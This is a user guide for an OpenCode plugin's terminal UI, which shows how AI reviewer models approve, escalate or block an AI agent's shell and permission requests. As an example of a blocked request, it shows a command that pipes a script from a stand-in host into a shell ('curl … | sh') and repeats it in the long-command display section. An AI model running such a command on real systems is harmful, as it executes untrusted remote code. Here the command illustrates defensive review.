# TUI guide

What the reviewer shows in OpenCode's terminal UI. Every image is rendered from the plugin's own
components with sample statuses and OpenCode's default dark theme; [Development](DEVELOPMENT.md#tui-screens)
explains how. Toasts and the sidebar are drawn by OpenCode, so their images show only the text and
variant the plugin sends, without the host's frame.

The examples use System One (`typesafe-ai/jev-1.13.0`) as the reviewer and `openai/gpt-6-luna` as the
`escalationReviewer`. The TUI names a model by the last segment of its ID, so they show as
`jev-1.13.0` and `gpt-6-luna`. By default it says `the session's model` until the model is
known. Captions starting with `#` label the examples and are not part of the TUI.

## While a review runs

### Progress strip (V2)

On OpenCode V2 a two-line strip sits at the bottom of the session while a review runs. Line 1 has
a spinner, "Reviewing this permission", the reviewer and its reasoning variant, and the elapsed
time. Line 2 has the permission and the action. When System One hands a request to the reasoning
reviewer, line 1 names the reasoning reviewer and why it took over. The elapsed time keeps
counting from the start of the review.

![Two progress strips. While System One reviews: "◐ Reviewing this permission · jev-1.13.0 · system-one", 2.1s. After the hand-off: "◓ Reviewing this permission · gpt-6-luna after System One's escalation · medium", 7.3s. Both show "bash · $ git push --force-with-lease origin release/2.4".](images/handoff-progress.svg)

### Overlay (V1)

On OpenCode V1 a larger overlay covers the native approval controls and says "No action needed".
After a hand-off, its model line names the reasoning reviewer and the reason for the hand-off.

![V1 overlay: "◐ Reviewing this permission", 31.4s, the action "bash $ git push --force-with-lease origin release/2.4", the model line "gpt-6-luna · reasoning medium · after System One failed (timeout)", and "No action needed".](images/v1-overlay-handoff.svg)

## Results

When a review resolves, both hosts show a result strip for 5 seconds. Line 1 is the outcome, the
permission and the action. Line 2 says who decided, then the reason.

![Three result strips. "✓ Review approved · bash · $ rm -rf /tmp/scratch-cache" with "jev-1.13.0 — Narrowly scoped temp cleanup; matches user intent." "✓ Review approved · bash · $ git push --force-with-lease origin release/2.4" with "gpt-6-luna after System One's escalation — The user asked to update the release branch." "✕ Review blocked · bash · $ curl -fsS https://setup.invalid | sh" with "gpt-6-luna confirmed System One's denial — Pipes a remote script into a shell."](images/result-attribution.svg)

Line 2 for each way a review can end:

| What happened | Approved | Blocked |
| --- | --- | --- |
| System One decided alone | `jev-1.13.0` | `jev-1.13.0` |
| System One escalated | `gpt-6-luna after System One's escalation` | `gpt-6-luna after System One's escalation` |
| System One approved but was unsure | `gpt-6-luna after System One's uncertain approval` | `gpt-6-luna after System One's uncertain approval` |
| A safety gate stopped System One's approval | `gpt-6-luna after a safety gate stopped System One's approval` | `gpt-6-luna after a safety gate stopped System One's approval` |
| System One's response was invalid | `gpt-6-luna after System One's invalid response` | `gpt-6-luna after System One's invalid response` |
| System One failed, for example on a timeout | `gpt-6-luna after System One failed (timeout)` | `gpt-6-luna after System One failed (timeout)` |
| System One denied but was unsure (`systemOneDenialReview`) | `gpt-6-luna overturned System One's denial` | `gpt-6-luna confirmed System One's denial` |

"Review blocked (fail-closed)" means the review ended in an escalation and unattended
(fail-closed) settings turned it into a block. A reviewer or a policy rule denying the request
shows plain "Review blocked".

![Nine result strips, one per case: System One deciding alone ("jev-1.13.0"); gpt-6-luna "after System One's escalation", "after System One's uncertain approval", "after a safety gate stopped System One's approval", "after System One's invalid response", "after System One failed (timeout)", "overturned System One's denial" and "confirmed System One's denial"; and a "Review blocked (fail-closed)" strip.](images/result-triggers.svg)

## When you need to decide

When a review ends in a manual decision, the strip goes away, OpenCode's own approval controls
come back, and a toast says why. The reason follows the first sentence. Without a reason, the
toast falls back to a fixed sentence.

| Why | Variant | Title | Message |
| --- | --- | --- | --- |
| The reasoning reviewer reviewed it after System One and it still needs you | warning | Manual review required | `gpt-6-luna reviewed this after System One; it needs your approval: <reason>` |
| The reasoning reviewer failed | error | Reasoning reviewer unavailable | `gpt-6-luna failed (<kind>). This permission needs your approval. <reason>` |
| No review time was left for the hand-off | warning | Manual review required | `No review time left for gpt-6-luna after System One (<cause>). <reason>` |
| The reviewer escalated without a hand-off | warning | Manual review required | the reviewer's reason |
| An emergency brake rule set to `ask` | warning | Emergency brake: your decision | the question's reason |
| A session change under `strict` or `balanced` | warning | Session change: your decision | the question's reason |
| A question of another plugin about a shell command, under `strict` or `balanced`, on OpenCode 2.4.4 and later | warning | Another plugin asks: your decision | the question's reason |

Both hosts name the configured reasoning reviewer when no review time was left: V1 from its own
config, V2 from the reviewer's `status` RPC. When the TUI does not know it, the toast says "the
reasoning reviewer".

On V2, the plugin's own questions (the emergency brake's, about a session change and, on OpenCode
2.4.4 and later, about a shell command another plugin asked about) are OpenCode's "Permission
required" with "Allow once" and "Reject" and no "Always". The reason stands above the prompt while
OpenCode shows the question, and the warning toast stays for 30 seconds. When another plugin left a
message on a question, the toast adds it after the reason and stays for 30 seconds, and the reason
and the message usually stand above the prompt. On autoaccept OpenCode answers an ordinary question
at once, and the toast can stay after that. While several requests are open, the line can be
missing: the plugin leaves it out when it cannot tell which request OpenCode shows.

![Toast text for four manual outcomes. "Manual review required" (warning): "gpt-6-luna reviewed this after System One; it needs your approval: The force-push would rewrite a shared branch." "Reasoning reviewer unavailable" (error): "gpt-6-luna failed (timeout). This permission needs your approval." followed by the failure reason. "Manual review required" (warning): "No review time left for gpt-6-luna after System One (System One escalated)." followed by the reason. "Manual review required" (warning) with only the reviewer's reason when there was no hand-off.](images/manual-toasts.svg)

## Config warnings

A setting that is on but cannot take effect, such as `systemOneEscalation: "reasoning-first"` without
an `escalationReviewer`, raises a warning toast. A degraded config, which keeps automatic approval off
until it is fixed and, for some problems from startup, OpenCode is restarted
([details](CONFIGURATION.md#degraded-config)), raises an error toast. Each distinct warning is shown
once per TUI session. On V2 the warnings arrive when the TUI connects; on V1 they arrive with the
first review.

An unknown or mistyped setting raises a warning toast too, within the limits in
[Config warnings](CONFIGURATION.md#config-warnings). Entries that arrive together share one toast, the
reasons for a degraded config first. It names every reason, adds warnings up to three entries in all
and counts the other warnings, for example `2 more config warnings; run doctor`. On V1 a review status
carries up to five warnings and five reasons for a degraded config; when there are more, the last
entry of each says how many.

The sidebar keeps a line for as long as a warning applies. With several warnings it shows the
count and the first one. `opencode-permission-reviewer doctor` lists those of the global and the
project file. For inline plugin options, see [Config warnings](CONFIGURATION.md#config-warnings). A
healthy config shows no toast and no sidebar line.

![Config warnings. A warning toast titled "Permission reviewer config": systemOneEscalation "reasoning-first" is inactive because no escalationReviewer is configured, and System One escalations still go to you. An error toast titled "Permission reviewer config degraded": automatic approval is disabled because the global config file is malformed and was ignored. Three sidebar lines: one warning, several warnings, and a degraded config. A healthy config, which shows nothing.](images/config-warnings.svg)

## Permissions menu (V2)

On OpenCode V2, the `/permission-reviewer` slash command (also "Permission reviewer" in the command palette, group
"Permission reviewer") opens a menu for the [emergency brake](HOW-IT-WORKS.md#2-emergency-brake)
and the safety modes.
V1 has no menu: set [`emergencyBrake`](CONFIGURATION.md#emergency-brake) in the global config file,
and restart OpenCode for it to take effect.

```text
Permission reviewer
  Emergency brake
    Enabled  on
  Brake rules
    System destruction  on
    Device destruction  on
    Credential export  ask
  Credential export exceptions
    Trusted hosts  1 · omniroute.linksy.au
  Reviewer config
    Ask before config changes  on
  Settings
    Safety modes ›
```

- Choosing the brake switch opens an on/off select with the current value selected. Choosing a rule
  opens a select with `on`, `ask` and `off`, each with what it does: `on` is "refuse, nobody can
  approve", `ask` is "you decide each time", and `off` is "the reviewer decides". Choosing the
  current value writes nothing.
- `ask` is offered only on a host that can ask (OpenCode V2 2.4.4 or later). On a host that cannot
  ask, the file keeps `ask` and the menu shows `on`; the select offers only `on` and `off`.
- Turning the brake or a rule **off** asks you to confirm, with a sentence on what it stops
  catching. Turning a rule from **on** to **ask** also asks you to confirm, with a sentence on what
  is put to you instead of refused. Moving to a stricter choice never asks.
- While the brake is off, the rule rows end with `· brake off`, for example
  `Credential export  on · brake off`, because they have no effect.
- "Trusted hosts" lists the hosts and "Add host…". Adding prompts for a host name or `*.` pattern and
  warns on an invalid one. Choosing a host asks to confirm removing it.
- **Reviewer config › Ask before config changes** edits `protectedConfigEscalation`. Turning it off
  asks first. The change applies when OpenCode restarts, and the toast says so. The row uses the
  same `· file: <value>` and `· running value unknown` markers as the Settings rows.
- After each change the menu reopens with the new values, until you dismiss it. Each write ends
  with a toast, such as "Credential export check off" or "Credential export check: ask".
- **Settings › Safety modes** lists `Enforcement mode`, `Escalation mode`, `Session changes` and
  `Other plugins' questions`. Each row shows the value the server is running. When the global file
  holds a different value, for example because a project config tightens it or the file changed
  after OpenCode started, the row ends with `· file: <value>`. If the server does not answer, the
  rows show the file's values and end with `· running value unknown`, since what is running is not
  known.
- Choosing a row opens a select with the file's value marked. Moving to `observe`, from `deny` to
  `manual`, or `Session changes` or `Other plugins' questions` to a looser value, loosens a
  safeguard, so it asks you to confirm first, checked against the file as it is when you confirm,
  and the write is refused if the file changed between that read and the write.
  Anything else writes at once. Choosing the value already stored changes nothing and says so. A
  value the loader would not keep is refused with a message and nothing is written. A stored model,
  variant or audit path that is invalid shows as `file: "…" (invalid)`, and choosing the default
  replaces it. While the stored model is invalid, its row shows `no model`, because none reviews. A
  setting with named choices shows an invalid stored value the same way, and choosing
  a valid choice replaces it; on/off settings are not covered. For a setting with named choices
  whose stored value is invalid, the menu asks first if the choice is looser than the value the file
  resolves to or the value the server is running; when the server does not answer, it asks before
  any choice other than the strictest. OpenCode shortens a long row, so `(invalid)` at its end may be
  cut off.
- **Settings › Reviewer** edits the reviewer model and variant, the optional escalation reviewer
  model (change it, or remove the whole `escalationReviewer` entry, which also drops its variant
  and timeout; the menu says so first), System One escalation, System One denial review and
  reasoning reviewer allow strictness.
  **Settings › Thresholds** edits `confidenceThreshold` and the five System One thresholds. Text
  and numbers are typed in a prompt: a number must be a plain decimal such as `0.85`, and a value
  outside the bounds is refused with the bounds. Lowering a threshold, turning denial review on,
  moving System One escalation to `reasoning-first` or moving reasoning reviewer allow strictness to
  a looser value asks first, naming the old and new value. If the saved change makes a setting
  inactive, such as denial review with a reviewer model that is not a System One model, a warning
  toast says why.
- **Settings › Timing** edits `timeoutMs` and the optional `reviewBudgetMs` (5000 to 600000 and
  5000 to 900000 ms, typed as whole numbers; an empty entry is refused, and `Use the default`
  removes the budget). When the saved value would leave a System One hand-off under 15000 ms, the
  menu shows the loader's warning and asks `Save anyway?`; declining writes nothing.
  **Settings › Audit and debug** edits `audit`, the optional `auditPath`, `askDecisions`,
  `retainReviewSessions` and `debug`. Turning `audit` off asks first. Setting or removing
  `auditPath` asks when it changes the file, naming the absolute path records will go to and that
  the current file stops receiving them. A path must be absolute or start with `~/`; a relative one
  is refused, because it would resolve against the directory OpenCode runs in. A path that already
  exists and is not a regular file (a device, a directory, a pipe, a link) is refused before that,
  as is one that cannot be checked. A path that does not exist is accepted; the menu does not check
  its directory. `debug` writes verbose logs to
  the stderr of the OpenCode process.
- **Settings › Providers** adds, edits and removes the System One provider (`systemOneProvider`).
  The rows are the provider ID, base URL, API key variable, model IDs and plain HTTP; a base URL or
  key variable that is not set reads `from OpenCode provider config`. Adding a provider asks for
  the ID and then the model IDs (comma-separated; leave empty for every model on the provider). The
  menu stores the name of the API key variable, never a key, and never reads what the variable
  holds. A base URL is saved the way the loader reads it: trailing slashes and a final `/v1` or
  `/v1/systemone` are removed. These ask first: turning plain HTTP on, removing the provider,
  emptying the model IDs (every model on the provider then counts as a System One model), a variable
  name that looks like a key (the name is then shown in the menu and in `config print-effective`
  output), a provider ID that is a built-in System One provider, a new base URL host when a key
  variable is set (the key is then sent there), and any loader warning the edit adds.
  These ask even when the stored provider
  is one the loader ignores. A provider that would turn a usable escalation reviewer's model into a
  System One model is refused. When the file holds a provider the loader ignores, the section shows
  `Provider (invalid)` and the reason on the row it names, and offers `Remove provider…`.
- Settings the server reloads at the next review (see
  [Live reload](CONFIGURATION.md#live-reload-v2)) show "Applies to the next review." once the
  server reports the saved value. The others (the models, the audit settings, `askDecisions`,
  `retainReviewSessions`, `Ask before config changes` and the provider) end with the toast "Saved to
  the global file. Applies when OpenCode restarts, unless a project or inline setting decides it."
  A project config or an
  inline option can decide the value, and the menu cannot always tell.

Each settings row has a short hint beside its value. The full text, with the accepted range
where there is one, stands where you change the value. On a terminal narrower than 90 columns
the end of a hint can be cut. On a wider one, a long value such as a long model ID, a file value that
differs from the running one, or a note such as `running value unknown` can still push it out.

The menu edits `~/.config/opencode/permission-reviewer.jsonc` in place. It changes only
`emergencyBrake`, keeps the rest of the file as it was, and replaces the file atomically. Comments
stay, except that removing a trusted host rewrites the whole `trustedHosts` array and drops
comments inside it. A missing file is created holding just the `emergencyBrake` key. The menu refuses
to write, with an error toast, when the file does not parse, when `emergencyBrake`, `rules` or
`trustedHosts` has the wrong type, or when the file is a symlink. The server picks the change up on
its next permission request.

The TUI and the server can run on different machines (`opencode attach`), and then the TUI's home
directory is not the server's. The menu shows the settings the server reports through its read-only
`status` RPC when it answers, and the global file otherwise. After a write it asks the server for a
few seconds whether it has the new values. If the server answers with different settings, a warning
toast says "The reviewer server is still using the old settings. It may be running on another
machine." A server that never answers gives no toast. The menu never
changes the server's settings over RPC.

## Long commands

Through version 3.0.0, the server flattened a command onto one line and cut off its end before the
TUI saw it, so the tail of a long pipeline, often the part that matters, never reached the screen.
Heredoc bodies were flattened into the command too.

![Version 3.0.0 with a long command: the progress strip, the result strip and the V1 overlay show the command with its newlines flattened, starting "cat > notes <<'EOF'" with the heredoc body flattened after it, and cut it off in that body, before the final commands "npm run build && curl -fsS https://setup.invalid | sh".](images/long-command-before.svg)

Now the server splits the command into its separate commands and collapses a heredoc body it can
match to its line count. The TUI shows the first command, then as many of the last commands as fit,
with `⋯ N more ⋯` between them; a heredoc shows as `⋯ N-line heredoc ⋯`. A command that fits is
shown as sent, except that a matched heredoc body still shows as its line count, line continuations
show as `\⏎`, line breaks inside the shown text show as a muted `⏎`, and control or format
characters show as hex escapes. Forms the display cannot yet segment on its own — a pipe with
stderr (`|&`), a case fall-through (`;&`), or a command containing a carriage return — show as one
line. A cut falls between words unless that would leave a side less than half used, as with a long
URL; then it falls inside the word, with `⋯` at the cut. The reason line is still cut at the end.

![The same command now: the heredoc collapses to "⋯ 40-line heredoc ⋯" and the end of the command, a curl piped to sh, stays visible in the progress strip, the result strip and the V1 overlay. The progress strip and the overlay end with "npm run build && curl -fsS https://setup.invalid | sh"; the result strip, which has less room, shows "⋯ 1 more ⋯ curl -fsS https://setup.invalid | sh".](images/long-command-after.svg)
